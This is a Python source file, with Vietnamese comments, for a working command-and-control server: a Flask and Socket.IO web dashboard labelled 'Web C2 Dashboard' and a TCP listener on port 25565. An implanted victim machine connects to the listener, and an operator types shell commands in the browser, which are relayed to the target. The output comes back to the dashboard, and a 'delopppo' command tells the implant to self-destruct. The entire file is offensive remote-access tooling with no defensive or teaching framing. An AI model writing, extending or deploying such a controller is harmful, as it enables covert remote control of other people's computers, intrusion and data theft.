import socket
import threading
from flask import Flask, render_template_string
from flask_socketio import SocketIO

app = Flask(__name__)
socketio = SocketIO(app, cors_allowed_origins="*")

# Biến lưu trữ kết nối
client_socket = None
client_address = None

HTML_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>Web C2 Dashboard</title>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/socket.io/4.0.1/socket.io.js"></script>
    <style>
        body { background-color: #121212; color: #00ff00; font-family: monospace; padding: 20px; }
        #terminal { background-color: #000; border: 1px solid #333; height: 400px; padding: 10px; overflow-y: scroll; white-space: pre-wrap; }
        #input-box { width: 80%; padding: 8px; background: #222; border: 1px solid #444; color: #fff; font-family: monospace; }
        button { padding: 8px 15px; background: #d9534f; color: white; border: none; cursor: pointer; }
    </style>
</head>
<body>
    <h2>Web Control Panel - Target: <span id="status" style="color: yellow;">Chờ kết nối...</span></h2>
    <div id="terminal"></div>
    <br>
    <input type="text" id="input-box" placeholder="Nhập lệnh (dir, ipconfig, delopppo)..." autofocus>
    <button onclick="sendCommand()">Gửi</button>

    <script>
        var socket = io();

        socket.on('status', function(data) {
            document.getElementById('status').innerText = data.msg;
        });

        socket.on('output', function(data) {
            var term = document.getElementById('terminal');
            term.innerText += data.data + "\\n";
            term.scrollTop = term.scrollHeight;
        });

        function sendCommand() {
            var box = document.getElementById('input-box');
            var cmd = box.value;
            if(cmd.trim() !== "") {
                document.getElementById('terminal').innerText += "Shell> " + cmd + "\\n";
                socket.emit('command', {command: cmd});
                box.value = "";
            }
        }

        document.getElementById('input-box').addEventListener("keypress", function(event) {
            if (event.key === "Enter") {
                sendCommand();
            }
        });
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(HTML_TEMPLATE)

@socketio.on('command')
def handle_command(data):
    global client_socket
    if client_socket:
        try:
            cmd = data['command']
            client_socket.send(cmd.encode('utf-8'))
            
            if cmd.strip().lower() == 'delopppo':
                socketio.emit('status', {'msg': 'Đã tự hủy'})
                client_socket.close()
                client_socket = None
                return
            
            response = client_socket.recv(4096).decode('utf-8', errors='ignore')
            socketio.emit('output', {'data': response})
        except Exception as e:
            socketio.emit('output', {'data': f"[-] Lỗi gửi lệnh: {str(e)}"})
    else:
        socketio.emit('output', {'data': "[-] Chưa có client nào kết nối!"})

def start_tcp_listener():
    global client_socket, client_address
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(('0.0.0.0', 25565))
    server.listen(5)
    print("[*] TCP Server đang lắng nghe cổng 25565...")

    while True:
        try:
            sock, addr = server.accept()
            client_socket = sock
            client_address = addr
            print(f"[+] Đã kết nối thành công từ: {addr[0]}:{addr[1]}")
            with app.app_context():
                socketio.emit('status', {'msg': f"{addr[0]}:{addr[1]}"})
        except Exception as e:
            print(f"[-] Lỗi kết nối TCP: {e}")

if __name__ == '__main__':
    # Chạy luồng lắng nghe TCP ngầm
    t = threading.Thread(target=start_tcp_listener, daemon=True)
    t.start()
    
    # Chạy Web Server
    print("[*] Web Dashboard đang chạy tại: http://127.0.0.1:5000")
    socketio.run(app, host='0.0.0.0', port=5000, allow_unsafe_werkzeug=True)
